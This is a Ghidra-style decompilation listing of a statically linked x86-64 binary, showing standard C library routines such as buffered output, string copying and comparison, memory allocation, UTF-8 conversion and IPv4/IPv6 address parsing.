// Function: FUN_00408680 @ 00408680
// ---------------------------------------------------------

int FUN_00408680(undefined8 param_1,undefined8 param_2)

{
  long lVar1;
  long lVar2;
  
  lVar1 = FUN_00405330();
  lVar2 = FUN_00408760(param_1,1,lVar1,param_2);
  return -(uint)(lVar1 != lVar2);
}


// ---------------------------------------------------------
// Function: FUN_004086b5 @ 004086b5
// ---------------------------------------------------------

undefined1  [16] FUN_004086b5(long param_1,ulong param_2,long param_3)

{
  int iVar1;
  ulong uVar2;
  ulong uVar3;
  undefined1 auVar4 [16];
  undefined8 uStack_28;
  
  if ((*(long *)(param_3 + 0x20) == 0) && (iVar1 = FUN_00408567(param_3), iVar1 != 0)) {
    uVar2 = 0;
  }
  else {
    if ((ulong)(*(long *)(param_3 + 0x20) - *(long *)(param_3 + 0x28)) < param_2) {
                    /* WARNING: Could not recover jumptable at 0x004086f0. Too many branches */
                    /* WARNING: Treating indirect jump as call */
      auVar4 = (**(code **)(param_3 + 0x48))(param_3,param_1,param_2,uStack_28);
      return auVar4;
    }
    uVar2 = param_2;
    if (*(char *)(param_3 + 0x8b) < '\0') {
      uVar3 = 0;
    }
    else {
      do {
        uVar3 = uVar2;
        if (uVar3 == 0) goto LAB_00408726;
        uVar2 = uVar3 - 1;
      } while (*(char *)(param_1 + -1 + uVar3) != '\n');
      uVar2 = (**(code **)(param_3 + 0x48))(param_3,param_1,uVar3);
      if (uVar2 < uVar3) goto LAB_00408758;
      param_1 = param_1 + uVar3;
      param_2 = param_2 - uVar3;
    }
LAB_00408726:
    FUN_00405953(*(undefined8 *)(param_3 + 0x28),param_1,param_2);
    *(long *)(param_3 + 0x28) = *(long *)(param_3 + 0x28) + param_2;
    uVar2 = param_2 + uVar3;
  }
LAB_00408758:
  auVar4._8_8_ = uStack_28;
  auVar4._0_8_ = uVar2;
  return auVar4;
}


// ---------------------------------------------------------
// Function: FUN_00408760 @ 00408760
// ---------------------------------------------------------

ulong FUN_00408760(undefined8 param_1,ulong param_2,ulong param_3,long param_4)

{
  int iVar1;
  ulong uVar2;
  long lVar3;
  
  lVar3 = param_2 * param_3;
  if (param_2 == 0) {
    param_3 = 0;
  }
  iVar1 = 0;
  if (-1 < *(int *)(param_4 + 0x8c)) {
    iVar1 = FUN_00408338(param_4);
  }
  uVar2 = FUN_004086b5(param_1,lVar3,param_4);
  if (iVar1 != 0) {
    FUN_0040838c(param_4);
  }
  if (lVar3 - uVar2 != 0) {
    param_3 = uVar2 / param_2;
  }
  return param_3;
}


// ---------------------------------------------------------
// Function: FUN_004087f0 @ 004087f0
// ---------------------------------------------------------

void FUN_004087f0(ulong *param_1,ulong *param_2)

{
  char cVar1;
  ulong *puVar2;
  ulong uVar3;
  
  if ((((uint)param_1 ^ (uint)param_2) & 7) != 0) goto LAB_004088a8;
  if (((ulong)param_2 & 7) == 0) {
LAB_0040883b:
    uVar3 = *param_2;
    if ((uVar3 + 0xfefefefefefefeff & ~uVar3 & 0x8080808080808080) != 0) goto LAB_004088a8;
    do {
      puVar2 = param_1 + 1;
      param_2 = param_2 + 1;
      *param_1 = uVar3;
      uVar3 = *param_2;
      param_1 = puVar2;
    } while ((uVar3 + 0xfefefefefefefeff & ~uVar3 & 0x8080808080808080) == 0);
    cVar1 = (char)*param_2;
    *(char *)puVar2 = cVar1;
    while (cVar1 != '\0') {
      param_2 = (ulong *)((long)param_2 + 1);
      param_1 = (ulong *)((long)param_1 + 1);
LAB_004088a8:
      cVar1 = (char)*param_2;
      *(char *)param_1 = cVar1;
    }
  }
  else {
    uVar3 = *param_2;
    *(char *)param_1 = (char)uVar3;
    if ((char)uVar3 == '\0') {
      return;
    }
    do {
      param_2 = (ulong *)((long)param_2 + 1);
      param_1 = (ulong *)((long)param_1 + 1);
      if (((ulong)param_2 & 7) == 0) goto LAB_0040883b;
      cVar1 = *(char *)param_2;
      *(char *)param_1 = cVar1;
    } while (cVar1 != '\0');
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_004088c0 @ 004088c0
// ---------------------------------------------------------

int FUN_004088c0(byte *param_1,byte *param_2)

{
  byte bVar1;
  byte bVar2;
  byte bVar3;
  
  bVar1 = *param_1;
  bVar2 = *param_2;
  bVar3 = bVar2;
  if (bVar2 == bVar1) {
    do {
      if (bVar3 == 0) {
        return 0;
      }
      param_1 = param_1 + 1;
      param_2 = param_2 + 1;
      bVar1 = *param_1;
      bVar2 = *param_2;
      bVar3 = bVar1;
    } while (bVar1 == bVar2);
  }
  return (uint)bVar1 - (uint)bVar2;
}


// ---------------------------------------------------------
// Function: FUN_004088f3 @ 004088f3
// ---------------------------------------------------------

ulong FUN_004088f3(int *param_1)

{
  int iVar1;
  ulong uStack_18;
  
  if (DAT_0060bf4c == 0) {
    return (ulong)DAT_0060bf4c;
  }
  while( true ) {
    LOCK();
    iVar1 = *param_1;
    *param_1 = 1;
    UNLOCK();
    if (iVar1 == 0) break;
    FUN_0040896b(param_1,param_1 + 1,1,1);
  }
  return uStack_18;
}


// ---------------------------------------------------------
// Function: FUN_0040896b @ 0040896b
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x004089d0) */

void FUN_0040896b(int *param_1,int *param_2,int param_3)

{
  int iVar1;
  
  iVar1 = 0x65;
  while (iVar1 = iVar1 + -1, iVar1 != 0) {
    if ((param_2 != (int *)0x0) && (*param_2 != 0)) goto LAB_004089a4;
    if (*param_1 != param_3) {
      return;
    }
  }
  if (param_2 != (int *)0x0) {
LAB_004089a4:
    LOCK();
    *param_2 = *param_2 + 1;
    UNLOCK();
  }
  while (param_3 == *param_1) {
    syscall();
  }
  if (param_2 != (int *)0x0) {
    LOCK();
    *param_2 = *param_2 + -1;
    UNLOCK();
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_004089e7 @ 004089e7
// ---------------------------------------------------------

undefined8 FUN_004089e7(void)

{
  syscall();
  return 0x9e;
}


// ---------------------------------------------------------
// Function: FUN_00408a00 @ 00408a00
// ---------------------------------------------------------

undefined1 * FUN_00408a00(ulong *param_1)

{
  undefined1 *puVar1;
  undefined4 *puVar2;
  ulong uVar3;
  ulong uVar4;
  undefined1 local_20 [16];
  
  uVar3 = *param_1;
  if (uVar3 < 0x7ffffffffffff000) {
    uVar3 = (-(int)uVar3 & 0xfff) + uVar3;
    if (DAT_0060bee0 == (undefined1 *)0x0) {
      syscall();
      DAT_0060bee0 = (undefined1 *)0x1000;
    }
    if (uVar3 < ~(ulong)DAT_0060bee0) {
      puVar1 = DAT_0060bf50 + -0x800000;
      if (DAT_0060bf50 < (undefined1 *)0x800001) {
        puVar1 = (undefined1 *)0x0;
      }
      if ((DAT_0060bee0 + uVar3 <= puVar1) || (DAT_0060bf50 <= DAT_0060bee0)) {
        puVar1 = &stack0xffffffffff7fffe0;
        if (local_20 < (undefined1 *)0x800001) {
          puVar1 = (undefined1 *)0x0;
        }
        if (((DAT_0060bee0 + uVar3 <= puVar1) || (local_20 <= DAT_0060bee0)) &&
           (syscall(), DAT_0060bee0 + uVar3 == (undefined1 *)0xc)) {
          *param_1 = uVar3;
          puVar1 = DAT_0060bee0;
          DAT_0060bee0 = (undefined1 *)0xc;
          return puVar1;
        }
      }
    }
    uVar4 = 0x1000L << ((byte)(DAT_0060bee8 >> 1) & 0x3f);
    if (uVar3 <= uVar4) {
      uVar3 = uVar4;
    }
    puVar1 = (undefined1 *)FUN_00407d6a(0,uVar3,3,0x22,0xffffffff,0);
    if (puVar1 == (undefined1 *)0xffffffffffffffff) {
      puVar1 = (undefined1 *)0x0;
    }
    else {
      DAT_0060bee8 = DAT_0060bee8 + 1;
      *param_1 = uVar3;
    }
  }
  else {
    puVar2 = (undefined4 *)FUN_00400b9f();
    *puVar2 = 0xc;
    puVar1 = (undefined1 *)0x0;
  }
  return puVar1;
}


// ---------------------------------------------------------
// Function: FUN_00408b6f @ 00408b6f
// ---------------------------------------------------------

byte * FUN_00408b6f(uint *param_1,undefined8 *param_2,byte *param_3,uint *param_4)

{
  byte bVar1;
  undefined4 *puVar2;
  byte *pbVar3;
  byte *pbVar4;
  uint uVar5;
  uint *puVar6;
  uint *puVar7;
  uint uVar8;
  long *in_FS_OFFSET;
  
  puVar7 = (uint *)*param_2;
  pbVar4 = param_3;
  if ((param_4 != (uint *)0x0) && (uVar8 = *param_4, uVar8 != 0)) {
    if (param_1 == (uint *)0x0) goto LAB_00408c72;
    *param_4 = 0;
    goto LAB_00408d54;
  }
  if (**(long **)(*in_FS_OFFSET + 200) == 0) {
    if (param_1 == (uint *)0x0) {
      pbVar4 = (byte *)FUN_00405330(puVar7);
      return pbVar4;
    }
    for (; pbVar4 != (byte *)0x0; pbVar4 = pbVar4 + -1) {
      uVar8 = *puVar7;
      if ((byte)uVar8 == 0) goto LAB_00408dd2;
      puVar7 = (uint *)((long)puVar7 + 1);
      *param_1 = (int)(char)(byte)uVar8 & 0xdfff;
      param_1 = param_1 + 1;
    }
  }
  else {
    pbVar3 = param_3;
    puVar6 = puVar7;
    if (param_1 == (uint *)0x0) {
      do {
        pbVar4 = pbVar3;
        puVar7 = puVar6;
        if (((byte)*puVar6 - 1 < 0x7f) && (((ulong)puVar6 & 3) == 0)) {
          for (; pbVar4 = (byte *)(((long)pbVar3 - (long)puVar7) + (long)puVar6),
              ((*puVar7 + 0xfefefeff | *puVar7) & 0x80808080) == 0; puVar7 = puVar7 + 1) {
          }
        }
        if ((byte)*puVar7 - 1 < 0x7f) {
LAB_00408c16:
          puVar6 = (uint *)((long)puVar7 + 1);
        }
        else {
          uVar8 = (byte)*puVar7 - 0xc2;
          if (0x32 < uVar8) goto LAB_00408dc8;
          puVar7 = (uint *)((long)puVar7 + 1);
          uVar8 = *(uint *)(&DAT_0040a640 + (ulong)uVar8 * 4);
LAB_00408c72:
          uVar5 = (uint)(byte)((byte)*puVar7 >> 3);
          if (((uVar5 - 0x10 | ((int)uVar8 >> 0x1a) + uVar5) & 0xfffffff8) != 0) goto LAB_00408d72;
          if ((uVar8 >> 0x19 & 1) == 0) goto LAB_00408c16;
          if (0x3f < *(byte *)((long)puVar7 + 1) - 0x80) goto LAB_00408db2;
          if ((uVar8 >> 0x13 & 1) == 0) {
            puVar6 = (uint *)((long)puVar7 + 2);
          }
          else {
            if (0x3f < *(byte *)((long)puVar7 + 2) - 0x80) goto LAB_00408db2;
            puVar6 = (uint *)((long)puVar7 + 3);
          }
        }
        pbVar3 = pbVar4 + -1;
      } while( true );
    }
    for (; pbVar4 != (byte *)0x0; pbVar4 = pbVar4 + -1) {
      if (((byte)*puVar7 - 1 < 0x7f) && (((ulong)puVar7 & 3) == 0)) {
        for (; ((byte *)0x4 < pbVar4 && (((*puVar7 + 0xfefefeff | *puVar7) & 0x80808080) == 0));
            puVar7 = puVar7 + 1) {
          pbVar4 = pbVar4 + -4;
          *param_1 = (uint)(byte)*puVar7;
          param_1[1] = (uint)*(byte *)((long)puVar7 + 1);
          param_1[2] = (uint)*(byte *)((long)puVar7 + 2);
          param_1[3] = (uint)*(byte *)((long)puVar7 + 3);
          param_1 = param_1 + 4;
        }
      }
      bVar1 = (byte)*puVar7;
      if (bVar1 - 1 < 0x7f) {
        puVar7 = (uint *)((long)puVar7 + 1);
        *param_1 = (uint)bVar1;
      }
      else {
        uVar8 = bVar1 - 0xc2;
        if (0x32 < uVar8) goto LAB_00408dc8;
        uVar8 = *(uint *)(&DAT_0040a640 + (ulong)uVar8 * 4);
        puVar7 = (uint *)((long)puVar7 + 1);
LAB_00408d54:
        uVar5 = (uint)(byte)((byte)*puVar7 >> 3);
        if (((uVar5 - 0x10 | ((int)uVar8 >> 0x1a) + uVar5) & 0xfffffff8) != 0) goto LAB_00408d72;
        uVar8 = (byte)*puVar7 - 0x80 | uVar8 << 6;
        if ((int)uVar8 < 0) {
          uVar5 = *(byte *)((long)puVar7 + 1) - 0x80;
          if (0x3f < uVar5) goto LAB_00408db2;
          uVar8 = uVar8 << 6 | uVar5;
          if ((int)uVar8 < 0) {
            uVar5 = *(byte *)((long)puVar7 + 2) - 0x80;
            if (0x3f < uVar5) goto LAB_00408db2;
            puVar7 = (uint *)((long)puVar7 + 3);
            uVar8 = uVar8 << 6 | uVar5;
          }
          else {
            puVar7 = (uint *)((long)puVar7 + 2);
          }
        }
        else {
          puVar7 = (uint *)((long)puVar7 + 1);
        }
        *param_1 = uVar8;
      }
      param_1 = param_1 + 1;
    }
  }
  goto LAB_00408dfa;
LAB_00408db2:
  puVar7 = (uint *)((long)puVar7 + -1);
  goto LAB_00408de6;
LAB_00408d72:
  puVar7 = (uint *)((long)puVar7 + -1);
  if (uVar8 == 0) {
LAB_00408dc8:
    if ((byte)*puVar7 == 0) {
      if (param_1 != (uint *)0x0) {
LAB_00408dd2:
        *param_1 = 0;
        *param_2 = 0;
      }
      return param_3 + -(long)pbVar4;
    }
  }
LAB_00408de6:
  puVar2 = (undefined4 *)FUN_00400b9f();
  *puVar2 = 0x54;
  param_3 = (byte *)0xffffffffffffffff;
  if (param_1 != (uint *)0x0) {
LAB_00408dfa:
    *param_2 = puVar7;
  }
  return param_3;
}


// ---------------------------------------------------------
// Function: FUN_00408e03 @ 00408e03
// ---------------------------------------------------------

undefined1  [16] FUN_00408e03(byte *param_1,uint param_2,undefined8 param_3)

{
  byte bVar1;
  byte bVar2;
  undefined8 uVar3;
  undefined4 *puVar4;
  byte bVar5;
  long *in_FS_OFFSET;
  undefined1 auVar6 [16];
  undefined1 auVar7 [16];
  undefined8 uStack_8;
  
  uVar3 = 1;
  if (param_1 == (byte *)0x0) goto LAB_00408f0d;
  bVar5 = (byte)param_2;
  if (param_2 < 0x80) {
    *param_1 = bVar5;
    auVar7._8_8_ = param_3;
    auVar7._0_8_ = 1;
    return auVar7;
  }
  param_3 = uStack_8;
  if (**(long **)(*in_FS_OFFSET + 200) == 0) {
    if (param_2 - 0xdf80 < 0x80) {
      *param_1 = bVar5;
      uVar3 = 1;
      goto LAB_00408f0d;
    }
  }
  else {
    bVar1 = (byte)((int)param_2 >> 6);
    if (param_2 < 0x800) {
      param_1[1] = bVar5 & 0x3f | 0x80;
      uVar3 = 2;
      *param_1 = bVar1 | 0xc0;
      goto LAB_00408f0d;
    }
    bVar2 = (byte)((int)param_2 >> 0xc);
    if ((param_2 - 0xe000 < 0x2000) || (param_2 < 0xd800)) {
      *param_1 = bVar2 | 0xe0;
      param_1[2] = bVar5 & 0x3f | 0x80;
      uVar3 = 3;
      param_1[1] = bVar1 & 0x3f | 0x80;
      goto LAB_00408f0d;
    }
    if (param_2 - 0x10000 < 0x100000) {
      param_1[3] = bVar5 & 0x3f | 0x80;
      uVar3 = 4;
      *param_1 = (byte)((int)param_2 >> 0x12) | 0xf0;
      param_1[1] = bVar2 & 0x3f | 0x80;
      param_1[2] = bVar1 & 0x3f | 0x80;
      goto LAB_00408f0d;
    }
  }
  puVar4 = (undefined4 *)FUN_00400b9f();
  *puVar4 = 0x54;
  uVar3 = 0xffffffffffffffff;
LAB_00408f0d:
  auVar6._8_8_ = param_3;
  auVar6._0_8_ = uVar3;
  return auVar6;
}


// ---------------------------------------------------------
// Function: FUN_00408f17 @ 00408f17
// ---------------------------------------------------------

undefined4 FUN_00408f17(undefined8 param_1)

{
  int iVar1;
  undefined1 auStack_48 [16];
  undefined4 local_38;
  
  iVar1 = FUN_004029ec(1,0x80002,0);
  if (-1 < iVar1) {
    FUN_004093e0(auStack_48,param_1,0x10);
    iVar1 = FUN_00409413(iVar1,0x8933,auStack_48);
    syscall();
    if (-1 < iVar1) {
      return local_38;
    }
  }
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_00408f77 @ 00408f77
// ---------------------------------------------------------

undefined8 FUN_00408f77(char *param_1,long param_2)

{
  char cVar1;
  ulong uVar2;
  long lVar3;
  long lVar4;
  ulong *puVar5;
  int iVar6;
  char *local_50;
  ulong local_48 [5];
  
  lVar4 = 0;
  puVar5 = local_48;
  for (lVar3 = 8; lVar3 != 0; lVar3 = lVar3 + -1) {
    *(undefined4 *)puVar5 = 0;
    puVar5 = (ulong *)((long)puVar5 + 4);
  }
  while( true ) {
    uVar2 = FUN_00405083(param_1,&local_50,0);
    local_48[lVar4] = uVar2;
    if (local_50 == param_1) {
      return 0;
    }
    cVar1 = *local_50;
    if ((cVar1 != '\0') && (cVar1 != '.')) {
      return 0;
    }
    if (9 < (int)*param_1 - 0x30U) {
      return 0;
    }
    if (cVar1 == '\0') break;
    lVar4 = lVar4 + 1;
    param_1 = local_50 + 1;
    if (lVar4 == 4) {
      return 0;
    }
  }
  iVar6 = (int)lVar4;
  if (iVar6 == 1) {
LAB_00408fef:
    local_48[2] = local_48[1] & 0xffff;
    local_48[1] = local_48[1] >> 0x10;
  }
  else if (iVar6 != 2) {
    if (iVar6 != 0) goto LAB_0040901b;
    local_48[1] = (ulong)((uint)local_48[0] & 0xffffff);
    local_48[0] = local_48[0] >> 0x18;
    goto LAB_00408fef;
  }
  local_48[3] = local_48[2] & 0xff;
  local_48[2] = local_48[2] >> 8;
LAB_0040901b:
  lVar3 = 0;
  do {
    if (0xff < local_48[lVar3]) {
      return 0;
    }
    *(char *)(param_2 + lVar3) = (char)local_48[lVar3];
    lVar3 = lVar3 + 1;
  } while (lVar3 != 4);
  return 1;
}


// ---------------------------------------------------------
// Function: FUN_00409073 @ 00409073
// ---------------------------------------------------------

ulong FUN_00409073(int param_1,char *param_2,long param_3)

{
  char *pcVar1;
  char cVar2;
  int iVar3;
  uint uVar4;
  int iVar5;
  long lVar6;
  undefined4 *puVar7;
  long lVar8;
  uint uVar9;
  uint uVar10;
  long lVar11;
  undefined2 uVar12;
  bool bVar13;
  undefined2 local_38 [8];
  
  if (param_1 == 2) {
    lVar11 = 0;
    do {
      lVar8 = 0;
      iVar5 = 0;
      do {
        pcVar1 = param_2 + lVar8;
        iVar3 = (int)lVar8;
        lVar6 = (long)iVar3;
        if (9 < (int)*pcVar1 - 0x30U) {
          if (iVar3 == 0) {
            return 0;
          }
          if (iVar3 == 1) goto LAB_004090d5;
          lVar6 = 2;
          goto LAB_004090d0;
        }
        lVar8 = lVar8 + 1;
        iVar5 = iVar5 * 10 + -0x30 + (int)*pcVar1;
      } while (lVar8 != 3);
      lVar6 = 3;
LAB_004090d0:
      if (*param_2 == '0') {
        return 0;
      }
LAB_004090d5:
      if (0xff < iVar5) {
        return 0;
      }
      *(char *)(param_3 + lVar11) = (char)iVar5;
      if (param_2[lVar6] == '\0') {
        bVar13 = (int)lVar11 == 3;
        goto LAB_0040929c;
      }
      if (param_2[lVar6] != '.') {
        return 0;
      }
      lVar11 = lVar11 + 1;
      param_2 = param_2 + lVar6 + 1;
    } while (lVar11 != 4);
  }
  else {
    if (param_1 != 10) {
      puVar7 = (undefined4 *)FUN_00400b9f();
      *puVar7 = 0x61;
      return 0xffffffff;
    }
    if (*param_2 == ':') {
      if (param_2[1] != ':') {
        return 0;
      }
      param_2 = param_2 + 1;
    }
    uVar9 = 0xffffffff;
    uVar10 = 0;
    while ((*param_2 == ':' && (uVar9 == 0xffffffff))) {
      cVar2 = param_2[1];
      local_38[uVar10 & 7] = 0;
      param_2 = param_2 + 1;
      uVar9 = uVar10;
      if (cVar2 == '\0') {
        bVar13 = false;
        goto LAB_00409217;
      }
      if (uVar10 == 7) {
        return 0;
      }
LAB_004091f9:
      uVar10 = uVar10 + 1;
    }
    lVar11 = 0;
    iVar5 = 0;
    do {
      uVar12 = (undefined2)iVar5;
      lVar8 = (long)(int)lVar11;
      uVar4 = (int)param_2[lVar11] - 0x30;
      if (9 < uVar4) {
        iVar3 = (int)(char)(param_2[lVar11] | 0x20);
        if (5 < iVar3 - 0x61U) {
          if ((int)lVar11 == 0) {
            return 0;
          }
          goto LAB_004091a3;
        }
        uVar4 = iVar3 - 0x57;
      }
      lVar11 = lVar11 + 1;
      iVar5 = iVar5 * 0x10 + uVar4;
      uVar12 = (undefined2)iVar5;
    } while (lVar11 != 4);
    lVar8 = 4;
LAB_004091a3:
    local_38[uVar10 & 7] = uVar12;
    cVar2 = param_2[lVar8];
    if (cVar2 == '\0') {
      if ((-1 < (int)uVar9) || (uVar10 == 7)) {
        bVar13 = false;
LAB_00409206:
        if (uVar9 != 0xffffffff) {
LAB_00409217:
          FUN_004093ee(local_38 + (((long)(int)uVar9 + 7) - (long)(int)uVar10),local_38 + (int)uVar9
                       ,(long)(int)((uVar10 - uVar9) * 2 + 2));
          for (lVar11 = 0; (int)lVar11 < (int)(7 - uVar10); lVar11 = lVar11 + 1) {
            (local_38 + (int)uVar9)[lVar11] = 0;
          }
        }
        lVar11 = 0;
        do {
          uVar12 = *(undefined2 *)((long)local_38 + lVar11);
          *(char *)(param_3 + 1 + lVar11) = (char)uVar12;
          *(char *)(param_3 + lVar11) = (char)((ushort)uVar12 >> 8);
          lVar11 = lVar11 + 2;
        } while (lVar11 != 0x10);
        if (!bVar13) {
          return 1;
        }
        iVar5 = FUN_00409073(2,param_2,param_3 + 0xc);
        bVar13 = 0 < iVar5;
LAB_0040929c:
        return (ulong)bVar13;
      }
    }
    else if (uVar10 != 7) {
      if (cVar2 == ':') {
        param_2 = param_2 + lVar8 + 1;
        goto LAB_004091f9;
      }
      if ((cVar2 == '.') && ((5 < (int)uVar10 || (-1 < (int)uVar9)))) {
        uVar10 = uVar10 + 1;
        bVar13 = true;
        goto LAB_00409206;
      }
    }
  }
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_004092ca @ 004092ca
// ---------------------------------------------------------

void FUN_004092ca(long param_1)

{
  if (param_1 != 0) {
    if (-1 < *(int *)(param_1 + 0x8c)) {
      FUN_00408338();
    }
    if (*(ulong *)(param_1 + 0x38) < *(ulong *)(param_1 + 0x28)) {
      (**(code **)(param_1 + 0x48))(param_1,0,0);
    }
    if (*(ulong *)(param_1 + 8) < *(ulong *)(param_1 + 0x10)) {
                    /* WARNING: Could not recover jumptable at 0x00409313. Too many branches */
                    /* WARNING: Treating indirect jump as call */
      (**(code **)(param_1 + 0x50))(param_1,*(ulong *)(param_1 + 8) - *(ulong *)(param_1 + 0x10),1);
      return;
    }
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00409317 @ 00409317
// ---------------------------------------------------------

void FUN_00409317(void)

{
  long *plVar1;
  long lVar2;
  
  plVar1 = (long *)FUN_004093b7();
  for (lVar2 = *plVar1; lVar2 != 0; lVar2 = *(long *)(lVar2 + 0x70)) {
    FUN_004092ca(lVar2);
  }
  FUN_004092ca(DAT_0060bef0);
  FUN_004092ca(PTR_DAT_0060b208);
  return;
}


// ---------------------------------------------------------
// Function: FUN_0040934c @ 0040934c
// ---------------------------------------------------------

int FUN_0040934c(uint *param_1)

{
  uint uVar1;
  int iVar2;
  
  *(byte *)((long)param_1 + 0x8a) =
       *(byte *)((long)param_1 + 0x8a) - 1 | *(byte *)((long)param_1 + 0x8a);
  if (*(ulong *)(param_1 + 0xe) < *(ulong *)(param_1 + 10)) {
    (**(code **)(param_1 + 0x12))(param_1,0,0);
  }
  uVar1 = *param_1;
  param_1[8] = 0;
  param_1[9] = 0;
  param_1[0xe] = 0;
  param_1[0xf] = 0;
  param_1[10] = 0;
  param_1[0xb] = 0;
  if ((uVar1 & 4) == 0) {
    iVar2 = (int)(uVar1 << 0x1b) >> 0x1f;
    *(long *)(param_1 + 4) = *(long *)(param_1 + 0x18) + *(long *)(param_1 + 0x16);
    *(long *)(param_1 + 2) = *(long *)(param_1 + 0x18) + *(long *)(param_1 + 0x16);
  }
  else {
    *param_1 = uVar1 | 0x20;
    iVar2 = -1;
  }
  return iVar2;
}


// ---------------------------------------------------------
// Function: FUN_004093b7 @ 004093b7
// ---------------------------------------------------------

undefined1  [16] FUN_004093b7(void)

{
  undefined1 auVar1 [16];
  undefined8 uStack_8;
  
  FUN_004088f3(&DAT_0060bf00);
  auVar1._8_8_ = uStack_8;
  auVar1._0_8_ = &DAT_0060bef8;
  return auVar1;
}


// ---------------------------------------------------------
// Function: FUN_004093e0 @ 004093e0
// ---------------------------------------------------------

undefined8 FUN_004093e0(undefined8 param_1)

{
  FUN_00409460();
  return param_1;
}


// ---------------------------------------------------------
// Function: FUN_004093ee @ 004093ee
// ---------------------------------------------------------

undefined8 * FUN_004093ee(undefined8 *param_1,undefined8 *param_2,ulong param_3)

{
  undefined8 *puVar1;
  ulong uVar2;
  uint uVar3;
  undefined1 *puVar4;
  undefined1 *puVar5;
  
  if (param_3 <= (ulong)((long)param_1 - (long)param_2)) {
    puVar1 = param_1;
    if (7 < param_3) {
      uVar2 = (ulong)param_1 & 7;
      while (uVar2 != 0) {
        *(undefined1 *)param_1 = *(undefined1 *)param_2;
        param_3 = param_3 - 1;
        uVar2 = (ulong)((long)param_1 + 1) & 7;
        param_1 = (undefined8 *)((long)param_1 + 1);
        param_2 = (undefined8 *)((long)param_2 + 1);
      }
    }
    for (uVar2 = param_3 >> 3; uVar2 != 0; uVar2 = uVar2 - 1) {
      *param_1 = *param_2;
      param_2 = param_2 + 1;
      param_1 = param_1 + 1;
    }
    uVar3 = (uint)param_3 & 7;
    if ((param_3 & 7) != 0) {
      do {
        *(undefined1 *)param_1 = *(undefined1 *)param_2;
        uVar3 = uVar3 - 1;
        param_2 = (undefined8 *)((long)param_2 + 1);
        param_1 = (undefined8 *)((long)param_1 + 1);
      } while (uVar3 != 0);
    }
    return puVar1;
  }
  puVar4 = (undefined1 *)((long)param_2 + (param_3 - 1));
  puVar5 = (undefined1 *)((long)param_1 + (param_3 - 1));
  for (; param_3 != 0; param_3 = param_3 - 1) {
    *puVar5 = *puVar4;
    puVar4 = puVar4 + -1;
    puVar5 = puVar5 + -1;
  }
  return (undefined8 *)(puVar5 + 1);
}


// ---------------------------------------------------------
// Function: FUN_00409413 @ 00409413
// ---------------------------------------------------------

void FUN_00409413(undefined8 param_1,int param_2)

{
  syscall();
  FUN_00400d00(0x10,(long)param_2);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00409460 @ 00409460
// ---------------------------------------------------------

ulong * FUN_00409460(ulong *param_1,ulong *param_2,ulong param_3)

{
  ulong uVar1;
  
  if ((((ulong)param_1 ^ (ulong)param_2) & 7) == 0) {
    for (; ((ulong)param_2 & 7) != 0; param_2 = (ulong *)((long)param_2 + 1)) {
      if ((param_3 == 0) || (uVar1 = *param_2, *(char *)param_1 = (char)uVar1, (char)uVar1 == '\0'))
      goto LAB_0040948f;
      param_3 = param_3 - 1;
      param_1 = (ulong *)((long)param_1 + 1);
    }
    if ((param_3 == 0) || ((char)*param_2 == '\0')) goto LAB_0040948f;
    if ((param_3 < 8) ||
       (uVar1 = *param_2, (~uVar1 & uVar1 + 0xfefefefefefefeff & 0x8080808080808080) != 0)) {
      *(char *)param_1 = (char)*param_2;
      goto LAB_00409478;
    }
    do {
      param_3 = param_3 - 8;
      *param_1 = uVar1;
      param_2 = param_2 + 1;
      param_1 = param_1 + 1;
      if (param_3 < 8) goto LAB_0040946e;
      uVar1 = *param_2;
    } while ((uVar1 + 0xfefefefefefefeff & ~uVar1 & 0x8080808080808080) == 0);
  }
  else {
LAB_0040946e:
    if (param_3 == 0) goto LAB_0040948f;
  }
  do {
    uVar1 = *param_2;
    *(char *)param_1 = (char)uVar1;
    if ((char)uVar1 == '\0') break;
LAB_00409478:
    param_2 = (ulong *)((long)param_2 + 1);
    param_1 = (ulong *)((long)param_1 + 1);
    param_3 = param_3 - 1;
  } while (param_3 != 0);
LAB_0040948f:
  FUN_00405985(param_1,0);
  return param_1;
}


// ---------------------------------------------------------
// Function: FUN_00409550 @ 00409550
// ---------------------------------------------------------

undefined8 FUN_00409550(void)

{
  undefined8 *puVar1;
  undefined8 uStack_18;
  
  for (puVar1 = &DAT_0060afd8; (code *)*puVar1 != (code *)0xffffffffffffffff; puVar1 = puVar1 + -1)
  {
    (*(code *)*puVar1)();
  }
  return uStack_18;
}


// ---------------------------------------------------------
// Function: FUN_00409573 @ 00409573
// ---------------------------------------------------------

undefined8 FUN_00409573(void)

{
  undefined8 in_RAX;
  
  FUN_004001f3();
  return in_RAX;
}


